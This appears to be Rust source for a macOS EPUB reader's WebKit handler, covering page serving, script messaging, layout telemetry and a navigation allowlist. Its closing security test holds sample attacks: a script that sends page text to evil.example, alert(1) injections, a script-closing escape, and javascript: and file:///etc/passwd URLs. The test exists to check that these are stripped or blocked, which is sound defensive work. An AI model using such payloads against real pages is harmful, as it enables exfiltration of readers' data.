use super::*;

#[derive(Default)]
pub struct Inbox {
    pub pages: Option<(usize, usize)>,
    pub open_ms: Option<f64>,
    pub turn_ms: Vec<f64>,
    pub frame_ms: Vec<f64>,
    pub scripted_turn: bool,
    pub tofu: u32,
    pub cjk_gap: u32,
    pub scroll: f64,
    pub anchor: Option<Anchor>,
    pub selection_token: u64,
    pub selection_ready: bool,
    pub selection_page: u32,
    pub selection_start: u32,
    pub selection_end: u32,
    pub selection_text: String,
    pub selection_rects: Vec<(f64, f64, f64, f64)>,
    pub selection_right: f64,
    pub measures: Vec<spike_library::margin::FreshMeasure>,
    pub layout_gen: u64,
    pub layout_hold: u64,
    pub layout_zoom: f64,
    pub doc: u64,
    pub view_h: f64,
    pub ready: bool,
    pub reload: bool,
    pub did_reload: bool,
    pub turn_started: Option<Instant>,
    /// The last `turn_command` returned `no`. The poll latch clears; the walk stays.
    pub turn_declined: bool,
    pub hold: Option<u32>,
    pub hold_probe: u64,
    pub hold_missed: bool,
    pub figure: Option<String>,
    pub figure_lost: bool,
    pub sentence: Option<u32>,
    pub pinned: Option<u32>,
    pub pin_missed: bool,
    pub await_nav: bool,
    pub nav_done: bool,
    pub sample: Option<serde_json::Value>,
    pub gap_ratio: Option<f64>,
    pub page_w: f64,
    pub page_h: f64,
    pub page_x: f64,
    pub bar_w: f64,
    pub stage_w: f64,
    pub plain: String,
    pub bold_prefixes: Vec<String>,
    pub layout: Option<serde_json::Value>,
    pub page_ready_ms: Option<f64>,
    pub ready_since_process_ms: Option<f64>,
    pub chapter_ms: Option<f64>,
    pub break_source: Option<String>,
    pub view_w: f64,
    pub leaf: bool,
    pub trim: String,
    pub page_source: String,
    pub title: String,
    pub fill_gap: Option<f64>,
    pub line_h: Option<f64>,
    pub last_bottom: Option<f64>,
    pub footer_text_top: Option<f64>,
    pub footer_left: Option<f64>,
    pub footer_right: Option<f64>,
    pub footer_font: String,
    pub footer_variant: String,
    pub footer_size: String,
    pub measure_left: Option<f64>,
    pub measure_right: Option<f64>,
}

impl Inbox {
    pub(crate) fn keep_figure(
        &mut self,
        value: &serde_json::Value,
        probe: u64,
        known: Option<&str>,
    ) {
        crate::visit::keep_message_figure(
            &mut self.figure,
            &mut self.figure_lost,
            value,
            probe,
            known,
        );
    }

    pub(crate) fn clear_figure(&mut self) {
        crate::visit::drop_figure_mail(&mut self.figure, &mut self.figure_lost);
    }

    pub(crate) fn claim_document(&mut self) {
        spike_library::margin::claim_document(
            &mut self.doc,
            &mut self.layout_gen,
            &mut self.layout_hold,
            &mut self.measures,
        );
    }

    pub(crate) fn hold_layout(&mut self) {
        let gen = self.layout_gen;
        spike_library::margin::hold_layout(gen, &mut self.layout_hold, &mut self.measures);
    }

    pub(crate) fn take_place(&mut self, post: spike_library::margin::LayoutPost) -> bool {
        let frame = spike_library::margin::LayoutFrame {
            doc: self.doc,
            page_w: self.page_w,
            page_h: self.page_h,
            zoom: self.layout_zoom,
        };
        let hold = self.layout_hold;
        spike_library::margin::take_place(
            &frame,
            &mut self.layout_gen,
            hold,
            &mut self.measures,
            post,
        )
    }
}

define_class!(
    #[unsafe(super(objc2::runtime::NSObject))]
    #[thread_kind = MainThreadOnly]
    #[ivars = HandlerIvars]
    pub(super) struct WebHandler;

    unsafe impl NSObjectProtocol for WebHandler {}

    impl WebHandler {
        #[unsafe(method(webView:startURLSchemeTask:))]
        fn start_task(&self, _web: &AnyObject, task: &AnyObject) {
            let req: Retained<AnyObject> = unsafe { msg_send![task, request] };
            let url: Retained<objc2_foundation::NSURL> = unsafe { msg_send![&req, URL] };
            let path = url.path().map(|s| s.to_string()).unwrap_or_default();
            let key = normalize_href(&path);
            let mime = mime_of(&key);
            let bytes = self.ivars().files.book.files.get(&key).cloned();
            unsafe {
                let Some(bytes) = bytes else {
                    let err: Retained<AnyObject> = msg_send![
                        class(c"NSError"),
                        errorWithDomain: &*NSString::from_str("spike"),
                        code: 404isize,
                        userInfo: std::ptr::null::<AnyObject>()
                    ];
                    let _: () = msg_send![task, didFailWithError: &*err];
                    return;
                };
                let body = if key.ends_with(".xhtml") || key.ends_with(".html") || key.ends_with(".htm") {
                    let href = self.ivars().href.borrow().clone();
                    let breaks = self.ivars().breaks.borrow().slice_json(&href);
                    let on = crate::settings::bold_word_starts(&crate::settings::path());
                    let doc = self.ivars().inbox.borrow().doc;
                    inject(&bytes, &self.ivars().language, &breaks, on, doc)
                } else {
                    bytes
                };
                let resp_alloc: Allocated<AnyObject> = msg_send![class(c"NSURLResponse"), alloc];
                let resp: Retained<AnyObject> = msg_send![
                    resp_alloc,
                    initWithURL: &*url,
                    MIMEType: &*NSString::from_str(mime),
                    expectedContentLength: body.len() as isize,
                    textEncodingName: &*NSString::from_str("utf-8")
                ];
                let data = NSData::with_bytes(&body);
                let _: () = msg_send![task, didReceiveResponse: &*resp];
                let _: () = msg_send![task, didReceiveData: &*data];
                let _: () = msg_send![task, didFinish];
            }
        }

        #[unsafe(method(webView:stopURLSchemeTask:))]
        fn stop_task(&self, _web: &AnyObject, _task: &AnyObject) {}

        #[unsafe(method(webView:decidePolicyForNavigationAction:decisionHandler:))]
        fn decide_navigation(
            &self,
            _web: &AnyObject,
            action: &AnyObject,
            decision_handler: &block2::DynBlock<dyn Fn(isize)>,
        ) {
            const WK_NAVIGATION_ACTION_POLICY_CANCEL: isize = 0;
            const WK_NAVIGATION_ACTION_POLICY_ALLOW: isize = 1;
            let allowed = unsafe {
                let req: Option<Retained<AnyObject>> = msg_send![action, request];
                req.and_then(|r| {
                    let url: Option<Retained<objc2_foundation::NSURL>> = msg_send![&r, URL];
                    url.and_then(|u| u.absoluteString().map(|s| s.to_string()))
                })
                .is_some_and(|url| crate::web::is_allowed_epub_navigation_url(&url))
            };
            decision_handler.call((if allowed {
                WK_NAVIGATION_ACTION_POLICY_ALLOW
            } else {
                WK_NAVIGATION_ACTION_POLICY_CANCEL
            },));
        }

        #[unsafe(method(userContentController:didReceiveScriptMessage:))]
        fn message(&self, controller: &AnyObject, message: &AnyObject) {
            let _ = controller;
            let raw_body: Option<Retained<AnyObject>> = unsafe { msg_send![message, body] };
            let Some(raw_body) = raw_body else {
                return;
            };
            let is_nsstring: bool = unsafe {
                msg_send![&raw_body, isKindOfClass: <objc2_foundation::NSString as objc2::ClassType>::class()]
            };
            if !is_nsstring {
                tracing::warn!("ignoring non-NSString WKScriptMessage body from untrusted EPUB");
                return;
            }
            let body: Retained<NSString> = unsafe { Retained::cast_unchecked(raw_body) };
            let text = body.to_string();
            if let Ok(value) = serde_json::from_str::<serde_json::Value>(&text) {
                if value["kind"] == "breaks" {
                    let plans = crate::breaks::plans_from_json(&value);
                    let algo = value["algo"].as_str().unwrap_or("");
                    let stamp = value["stamp"].as_str().unwrap_or("");
                    let href = self.ivars().href.borrow().clone();
                    self.ivars().breaks.borrow_mut().harvest(&href, algo, stamp, plans);
                    return;
                }
                if !self.ivars().reports.get() {
                    return;
                }
                let route = crate::visit::script_route(&value);
                if route == crate::visit::ScriptRoute::Link {
                    if let Some(hook) = self.ivars().hook.borrow().clone() {
                        hook(&value);
                    }
                    return;
                }
                if route == crate::visit::ScriptRoute::Selection {
                    let href = self.ivars().href.borrow().clone();
                    let wrote = {
                        let mut inbox = self.ivars().inbox.borrow_mut();
                        record_epub_selection(&mut inbox, &href, &value)
                    };
                    if wrote {
                        write_inbox(&self.ivars().inbox.borrow(), &href);
                    }
                    return;
                }
                if route != crate::visit::ScriptRoute::Place {
                    return;
                }
                {
                    let live_doc = self.ivars().inbox.borrow().doc;
                    let posted_doc = value["doc"].as_u64().unwrap_or(0);
                    if !crate::visit::accept_place_message(
                        self.ivars().reports.get(),
                        live_doc,
                        posted_doc,
                    ) {
                        return;
                    }
                    let href = self.ivars().href.borrow().clone();
                    let report = crate::visit::page_report(&value);
                    let applied = handle_script(&value, &href);
                    {
                        let (probe, known) = SESSION.with(|session| {
                            let reader = &session.borrow().reader;
                            (reader.probe, reader.figure.clone())
                        });
                        let mut inbox = self.ivars().inbox.borrow_mut();
                        inbox.keep_figure(&value, probe, known.as_deref());
                    }
                    if !applied.paint {
                        return;
                    }
                    let turn = report.token.is_some() || (report.kind == "turn" && !report.chase);
                        if let (Some(page), Some(pages)) =
                        (value["page"].as_u64(), value["pages"].as_u64())
                    {
                        let mut inbox = self.ivars().inbox.borrow_mut();
                        let previous = inbox.pages;
                        inbox.pages = Some((page as usize, pages as usize));
                        let view_w = value["view_w"].as_f64().unwrap_or(0.0);
                        let view_h = value["view_h"].as_f64().unwrap_or(0.0);
                        let post = spike_library::margin::LayoutPost {
                            doc: value["doc"].as_u64().unwrap_or(0),
                            gen: value["layout_gen"].as_u64(),
                            view_w,
                            view_h,
                            anchors: value.get("anchors").map(crate::visit::fresh_measures),
                        };
                        let taken = inbox.take_place(post);
                        if taken {
                            if view_w > 0.0 {
                                inbox.view_w = view_w;
                            }
                            if view_h > 0.0 {
                                inbox.view_h = view_h;
                            }
                        }
                        inbox.sentence = value["sentence"].as_u64().map(|offset| offset as u32);
                        if !turn {
                            if let Some(missed) = value["missed"].as_bool() {
                                inbox.pin_missed = missed;
                            }
                            if let Some(pinned) = value["pinned"].as_u64() {
                                inbox.pinned = Some(pinned as u32);
                            }
                        }
                        if let Some(tofu) = value["tofu"].as_u64() {
                            inbox.tofu = tofu as u32;
                        }
                        if let Some(gap) = value["cjk_gap"].as_u64() {
                            inbox.cjk_gap = gap as u32;
                        }
                        if let Some(scroll) = value["sx"].as_f64() {
                            inbox.scroll = scroll;
                        }
                        if let Some(hold) = value["hold"].as_u64() {
                            inbox.hold = Some(hold as u32);
                            inbox.hold_probe = value["probe"].as_u64().unwrap_or(0);
                            inbox.hold_missed = false;
                            inbox.figure = None;
                            inbox.figure_lost = false;
                        } else if value["missed"].as_bool() == Some(true)
                            && value.get("pinned").is_none()
                            && value.get("figure").is_none()
                        {
                            let generation = value["probe"].as_u64().unwrap_or(0);
                            let current = SESSION.with(|session| session.borrow().reader.probe);
                            if generation == current {
                                inbox.hold = None;
                                inbox.hold_probe = generation;
                                inbox.hold_missed = true;
                            }
                        }
                        if value.get("sample").map(|item| !item.is_null()).unwrap_or(false) {
                            inbox.sample = Some(value["sample"].clone());
                        }
                        if let Some(source) = value["layout"]["break_source"].as_str() {
                            inbox.break_source = Some(source.to_string());
                        }
                        if value.get("layout").is_some_and(|item| !item.is_null()) {
                            if value["layout"]["gap_ratio"].is_null() {
                                inbox.gap_ratio = None;
                            } else if let Some(ratio) = value["layout"]["gap_ratio"].as_f64() {
                                inbox.gap_ratio = Some(ratio);
                            }
                            inbox.layout = Some(value["layout"].clone());
                        } else if let Some(ratio) = value["gap_ratio"].as_f64() {
                            inbox.gap_ratio = Some(ratio);
                        }
                        if inbox.page_ready_ms.is_none()
                            && value["layout"]["ready"] == true
                            && (inbox.view_w - inbox.page_w).abs() < 1.0
                            && inbox.page_w > 1.0
                        {
                            inbox.page_ready_ms =
                                Some(self.ivars().opened.elapsed().as_secs_f64() * 1000.0);
                            inbox.ready_since_process_ms = since_process_ms();
                        }
                        if let Some(leaf) = value["leaf"].as_bool() {
                            inbox.leaf = leaf;
                        }
                        inbox.fill_gap = value["fill_gap"].as_f64();
                        inbox.line_h = value["line_h"].as_f64();
                        inbox.last_bottom = value["last_bottom"].as_f64();
                        inbox.footer_text_top = value["footer_text_top"].as_f64();
                        inbox.footer_left = value["footer_left"].as_f64();
                        inbox.footer_right = value["footer_right"].as_f64();
                        if let Some(font) = value["footer_font"].as_str() {
                            inbox.footer_font = font.to_string();
                        }
                        if let Some(variant) = value["footer_variant"].as_str() {
                            inbox.footer_variant = variant.to_string();
                        }
                        if let Some(size) = value["footer_size"].as_str() {
                            inbox.footer_size = size.to_string();
                        }
                        inbox.measure_left = value["measure_left"].as_f64();
                        inbox.measure_right = value["measure_right"].as_f64();
                        if let Some(plain) = value["plain"].as_str() {
                            if !plain.is_empty() {
                                inbox.plain = plain.to_string();
                            }
                        }
                        if let Some(items) = value.get("bold_prefixes").and_then(|item| item.as_array())
                        {
                            inbox.bold_prefixes = items
                                .iter()
                                .filter_map(|item| item.as_str().map(str::to_string))
                                .collect();
                        }
                        if let Some(frames) = value.get("frames").and_then(|item| item.as_array()) {
                            inbox.frame_ms.extend(frames.iter().filter_map(|item| item.as_f64()));
                        }
                        if previous.is_some() && previous != inbox.pages {
                            if let Some(started) = inbox.turn_started.take() {
                                inbox.turn_ms.push(started.elapsed().as_secs_f64() * 1000.0);
                            }
                        }
                        drop(inbox);
                        let href = self.ivars().href.borrow().clone();
                        write_inbox(&self.ivars().inbox.borrow(), &href);
                        crate::web::poke(self);
                        if let Some(hook) = self.ivars().hook.borrow().clone() {
                            hook(&value);
                        }
                        return;
                    }
                    return;
                }
            }
        }

        #[unsafe(method(webView:didFinishNavigation:))]
        fn finished(&self, web: &AnyObject, _nav: &AnyObject) {
            if self.ivars().chapter_started.get().is_some() {
                self.ivars().chapter_armed.set(true);
            }
            let target = self.ivars().page_target.get();
            if target > 1.0 {
                eval(
                    web,
                    &page_target_js(target),
                    self.ivars().inbox.clone(),
                    self.ivars().href.borrow().clone(),
                    false,
                );
            }
            if !self.ivars().reports.get() {
                return;
            }
            let waiting = self.ivars().inbox.borrow().await_nav;
            if waiting {
                let mut inbox = self.ivars().inbox.borrow_mut();
                inbox.await_nav = false;
                inbox.nav_done = true;
                inbox.pages = None;
            }
            let open_ms = self.ivars().opened.elapsed().as_secs_f64() * 1000.0;
            {
                let mut inbox = self.ivars().inbox.borrow_mut();
                if inbox.open_ms.is_none() {
                    inbox.open_ms = Some(open_ms);
                }
                inbox.ready = true;
            }
            unsafe {
                let superview: *mut AnyObject = msg_send![web, superview];
                if !superview.is_null() {
                    let _: () = msg_send![superview, setNeedsDisplay: true];
                }
            }
            eval(
                web,
                "JSON.stringify(window.spikeBox())",
                self.ivars().inbox.clone(),
                self.ivars().href.borrow().clone(),
                false,
            );
            if self.ivars().inbox.borrow().anchor.is_none()
                && std::env::var("SPIKE_SELECT").as_deref() == Ok("1")
            {
                let needle = std::env::var("SPIKE_NEEDLE").unwrap_or_else(|_| {
                    if self.ivars().href.borrow().contains("25271") || self.ivars().href.borrow().contains("OEBPS") {
                        "朝花夕拾".into()
                    } else {
                        "truth universally acknowledged".into()
                    }
                });
                let js = format!(
                    r#"(function() {{
                      const root = document.body;
                      const text = root.textContent || '';
                      const needle = {needle:?};
                      const at = text.indexOf(needle);
                      if (at < 0) return 'miss';
                      window.spikePaint(at, at + needle.length);
                      const hit = {{start: at, end: at + needle.length, text: needle}};
                      window.webkit.messageHandlers.spike.postMessage(JSON.stringify(hit));
                      return JSON.stringify(hit);
                    }})()"#
                );
                eval(
                    web,
                    &js,
                    self.ivars().inbox.clone(),
                    self.ivars().href.borrow().clone(),
                    false,
                );
            }
            let anchor = self.ivars().inbox.borrow().anchor.clone();
            if let Some(Anchor::Epub { start, end, .. }) = anchor {
                eval(
                    web,
                    &format!("window.spikePaint({start}, {end})"),
                    self.ivars().inbox.clone(),
                    self.ivars().href.borrow().clone(),
                    false,
                );
            }
        }
    }
);

pub(super) fn record_epub_selection(
    inbox: &mut Inbox,
    href: &str,
    value: &serde_json::Value,
) -> bool {
    let start = value["start"].as_u64().unwrap_or(0) as u32;
    let end = value["end"].as_u64().unwrap_or(0) as u32;
    let selected = value["text"].as_str().unwrap_or("").to_string();
    if selected.trim().is_empty() {
        return false;
    }
    inbox.anchor = Some(Anchor::Epub {
        spine_href: href.to_string(),
        start,
        end,
        text: selected,
    });
    note_selection(inbox, value);
    if std::env::var("SPIKE_RELOAD").as_deref() == Ok("1") && !inbox.did_reload {
        inbox.reload = true;
    }
    true
}

pub(super) fn note_selection(inbox: &mut Inbox, value: &serde_json::Value) {
    inbox.selection_token = inbox.selection_token.wrapping_add(1);
    if let Some(measure) = crate::visit::selection_measure(value) {
        inbox.selection_ready = true;
        inbox.selection_page = measure.page;
        inbox.selection_start = measure.start;
        inbox.selection_end = measure.end;
        inbox.selection_text = measure.text;
        inbox.selection_rects = measure.rects;
        inbox.selection_right = measure.text_right;
    } else {
        inbox.selection_ready = false;
        inbox.selection_page = 0;
        inbox.selection_start = 0;
        inbox.selection_end = 0;
        inbox.selection_text.clear();
        inbox.selection_rects.clear();
        inbox.selection_right = 0.0;
    }
}

pub(crate) fn write_inbox(inbox: &Inbox, href: &str) {
    if !crate::verify_session::ipc_enabled() {
        return;
    }
    if inbox.open_ms.is_none() && inbox.pages.is_none() && inbox.anchor.is_none() {
        return;
    }
    // The two footer band fields are inserted after the macro. One more key
    // inside json! pushes serde_json past the crate recursion limit.
    let mut body = serde_json::json!({
        "href": href,
        "open_ms": inbox.open_ms,
        "turn_ms": inbox.turn_ms,
        "frame_ms": inbox.frame_ms,
        "frame_floor_ok": crate::reading::frames_within_floor(&inbox.frame_ms),
        "tofu": inbox.tofu,
        "cjk_gap": inbox.cjk_gap,
        "sx": inbox.scroll,
        "pages": inbox.pages,
        "anchor": inbox.anchor,
        "hold": inbox.hold,
        "pinned": inbox.pinned,
        "sample": inbox.sample,
        "gap_ratio": inbox.gap_ratio,
        "page_w": inbox.page_w,
        "page_h": inbox.page_h,
        "page_x": inbox.page_x,
        "bar_w": inbox.bar_w,
        "stage_w": inbox.stage_w,
        "plain": inbox.plain,
        "bold_prefixes": inbox.bold_prefixes,
        "layout": inbox.layout,
        "page_ready_ms": inbox.page_ready_ms,
        "since_process_ms": since_process_ms(),
        "ready_since_process_ms": inbox.ready_since_process_ms,
        "chapter_ms": inbox.chapter_ms,
        "break_source": inbox.break_source,
        "view_w": inbox.view_w,
        "leaf": inbox.leaf,
        "trim": inbox.trim,
        "page_source": inbox.page_source,
        "title": inbox.title,
        "fill_gap": inbox.fill_gap,
        "line_h": inbox.line_h,
        "footer_left": inbox.footer_left,
        "footer_right": inbox.footer_right,
        "footer_font": inbox.footer_font,
        "footer_variant": inbox.footer_variant,
        "footer_size": inbox.footer_size,
        "measure_left": inbox.measure_left,
        "measure_right": inbox.measure_right,
    });
    body["last_bottom"] = serde_json::json!(inbox.last_bottom);
    body["footer_text_top"] = serde_json::json!(inbox.footer_text_top);
    crate::verify_session::write_ipc(
        "webkit.json",
        serde_json::to_string_pretty(&body).unwrap_or_default(),
    );
}

#[cfg(test)]
mod security_tests {
    use crate::web::{
        build_epub_csp_meta, escape_inline_script_json, is_allowed_epub_navigation_url,
        strip_untrusted_scripts,
    };

    #[test]
    fn epub_csp_script_strip_json_escape_and_navigation_allowlist_block_untrusted_js() {
        let nonce = "deadbeef01234567";
        let meta = build_epub_csp_meta(nonce);
        assert!(meta.contains("default-src 'none'"), "{meta}");
        assert!(
            meta.contains("script-src 'nonce-deadbeef01234567'"),
            "{meta}"
        );

        let malicious = "<html><body><p>Hello</p><script>fetch('https://evil.example/?x='+document.body.innerText)</script><SCRIPT type=\"text/javascript\">alert(1)</SCRIPT><p>World</p></body></html>";
        let stripped = strip_untrusted_scripts(malicious);
        assert!(!stripped.contains("fetch("), "{stripped}");
        assert!(!stripped.contains("alert(1)"), "{stripped}");
        assert!(stripped.contains("<p>Hello</p>"), "{stripped}");
        assert!(stripped.contains("<p>World</p>"), "{stripped}");

        let escaped = escape_inline_script_json(r#""</script><script>evil()</script><!--x""#);
        assert!(!escaped.contains("</script>"), "{escaped}");
        assert!(escaped.contains("<\\/script>"), "{escaped}");
        assert!(!escaped.contains("<!--"), "{escaped}");

        assert!(is_allowed_epub_navigation_url("epub://book/ch1.xhtml"));
        assert!(is_allowed_epub_navigation_url("about:blank"));
        assert!(!is_allowed_epub_navigation_url(
            "https://evil.example/exfil"
        ));
        assert!(!is_allowed_epub_navigation_url("http://127.0.0.1:8080/"));
        assert!(!is_allowed_epub_navigation_url("javascript:alert(1)"));
        assert!(!is_allowed_epub_navigation_url("file:///etc/passwd"));
    }
}
